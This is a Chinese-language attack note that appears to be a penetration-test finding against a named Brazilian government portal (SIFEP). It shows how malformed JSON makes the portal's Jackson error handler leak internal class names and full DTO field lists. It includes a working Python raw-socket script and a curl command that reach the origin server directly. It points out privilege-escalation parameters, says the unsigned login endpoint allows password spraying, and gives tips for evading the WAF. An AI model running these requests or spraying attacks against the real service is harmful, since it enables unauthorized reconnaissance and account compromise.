# SIFEP：Jackson 未捕获异常原文回显 → 匿名枚举 6 个 DTO 完整字段

## 结论
SIFEP（门户 `/sifep-portal/ws/*` + 管理后台 `/sifep/ws/*`，Java/Spring + Jackson）的全局异常处理器
对**完全匿名**的畸形 JSON 不做兜底，把 Jackson 异常原文直接回给调用方（CWE-209）：

- 未知字段 → `UnrecognizedPropertyException: Unrecognized field "zzz" (class <全限定类名>), not marked as ignorable (N known properties: "f1","f2",...)`
- 类型不符 → `JsonMappingException: Can not instantiate value of type [simple type, class <实体类>] from String value ('abc')`
- 非 JSON → `JsonParseException ... at [Source: java.io.ByteArrayInputStream@<hash>]`

泄露内容：内部包/实体类名（`...rs.entity.admin.TipoUsuarioEntity`、`PerfilAcessoEntity`、
`...rs.requisicao.LoginRequisicao`、`UserRequisicao`、`EsqueciSenhaRequisicao`、`FaleConoscoRequisicao`）
以及每个 DTO 的**完整字段清单**。

实测枚举结果：
| 端点（相对 context path） | 泄露 DTO | 字段数 |
|---|---|---|
| `POST /<APP>/ws/perfil/obterPerfilDoUsuario` | `TipoUsuarioEntity` | 8（perfis/icAtivo/dhCriacao/usuarioAlteracao/nome/dhAtualizacao/id/usuarioCriacao） |
| `POST /<APP>-portal/ws/loginPortal/login` | `LoginRequisicao` | 20（email/senha/cpf/cnpj/token/tipoUsuarioId/abrangenciaId/orgaoId/ufId/municipioId/unidadeCaixa/cargo/…） |
| `POST /<APP>/ws/user/trocarSenha` | `UserRequisicao` | 22（含 userId/perfilUsuarioId/icAtivo/emailAlteracao/token） |
| `POST /<APP>-portal/ws/loginPortal/esqueciSenha` | `EsqueciSenhaRequisicao` | 4（token/email/senha/conteudo） |
| `POST /<APP>/ws/user/faleConosco` | `FaleConoscoRequisicao` | 9（arquivos/descricao/telefone/conteudo/orgao/tipo/titulo/nome/email） |
| `POST /<APP>/ws/permissao/listarPermissoesDoPerfil` | `PerfilAcessoEntity` | 8（permissoes/icAtivo/…） |

等于一次请求就交出管理模块结构、登录/改密/找回/联系接口的完整 DTO 契约，
并暴露 `tipoUsuarioId` / `perfilUsuarioId` / `icAtivo` 等越权/提权候选参数。

响应头还泄露 `Server: Apache/2.4.63 (Unix) OpenSSL/3.2.2` 与 CORS `Access-Control-Allow-Headers`
清单（`authCode, userId, userEmail, noencrypt, certificate, authorization`）—— 直接标定鉴权头候选。

## 前置条件
- SIFEP 443 可达（门户/管理后台可能不同子域；按环境 des/hml/prd 分）。
- 零账号、零 Cookie、零 Authorization（连前端常量 `authCode` 都不需要）。
- **原生 socket+TLS 或 `curl --noproxy '*' --resolve <HOST>:443:<ORIGIN_IP>` 直连源站**；
  走 mitmproxy/系统代理会 403/502 或拿到代理页（该类目标第一误报源）。
- `Content-Type: application/json`。

## 复现（原生 socket + TLS，最稳）
```python
import socket, ssl

HOST = "<SIFEP_HOST>"
IP   = "<ORIGIN_IP>"
PORT = 443
PATH = "/<APP>/ws/perfil/obterPerfilDoUsuario"   # 换成目标端点

def send(body: bytes, ctype: bytes = b"application/json"):
    ctx = ssl.SSLContext(ssl.PROTOCOL_TLS_CLIENT)
    ctx.check_hostname = False
    ctx.verify_mode = ssl.CERT_NONE
    with socket.create_connection((IP, PORT), timeout=15) as s:
        with ctx.wrap_socket(s, server_hostname=HOST) as ts:
            req = (b"POST " + PATH.encode() + b" HTTP/1.1\r\n"
                   b"Host: " + HOST.encode() + b"\r\n"
                   b"Content-Type: " + ctype + b"\r\n"
                   b"Content-Length: " + str(len(body)).encode() + b"\r\n"
                   b"Connection: close\r\n\r\n" + body)
            ts.sendall(req)
            buf = b""
            while True:
                chunk = ts.recv(65535)
                if not chunk:
                    break
                buf += chunk
    return buf

print(send(b'{"zzz":1}').decode("utf-8", "replace"))   # 类名 + 字段清单
print(send(b'"abc"').decode("utf-8", "replace"))       # 实体类全限定名
print(send(b'notjson').decode("utf-8", "replace"))     # 解析器 + 内部流
```

curl 等价：
```bash
curl -sk --noproxy '*' --resolve <HOST>:443:<ORIGIN_IP> \
  -H 'Content-Type: application/json' --data '{"zzz":1}' \
  "https://<HOST>/<APP>/ws/<endpoint>"
```

## 判据
```http
HTTP/1.1 400 Bad Request

com.fasterxml.jackson.databind.exc.UnrecognizedPropertyException:
Unrecognized field "zzz" (class br.gov.caixa.sifep.rs.entity.admin.TipoUsuarioEntity),
not marked as ignorable (8 known properties: "perfis", "icAtivo", "dhCriacao",
"usuarioAlteracao", "nome", "dhAtualizacao", "id", "usuarioCriacao")
```

## 边界（实测阴性，别夸大）
- 只回异常 `toString()`：**无 at 栈帧、无 WEB-INF/磁盘路径、无 SQL 错误**。
- `X-Original-URL` / `X-Rewrite-URL` / `X-Forwarded-Host` 对 401 无绕过。
- 结论是 CWE-209 信息泄露 + 参数契约泄露，不是 RCE/认证绕过。
- 该缺陷在多个业务端点普遍存在，属全局异常处理器配置问题，非单点。

## 附加：门户登录端点不强制 CMS 加签层
```
POST /<APP>-portal/ws/loginPortal/login  {"email":"<任意>","senha":"x"}
→ 200 {"temErro":true,"msgsErro":["Usuario ou senha inválidos"]}
```
说明前端 CryptoAuthentication 的 CMS 签名/加密只是客户端自觉，服务端未校验；
后续口令喷洒/参数玩弄可直接发明文，无需复刻前端密码学。
（若回 400 要求 cms/签名，则该部署确实强制，本条不适用。）

## 失败时的常见原因
| 现象 | 原因 / 处置 |
|---|---|
| HTML 代理页 / 假 200 | 走了系统代理：原生 socket 或 `--noproxy '*'` + `--resolve` |
| 400 但无 Jackson 文案 | 前置 WAF 拦截页；换浏览器 UA、降频、TLS 直连 |
| 404 / 302 | 环境子域（des/hml/prd）或 context path 不对 |
| 只有 400 空体 | 该端点已加统一异常兜底；换同应用其他业务端点试 |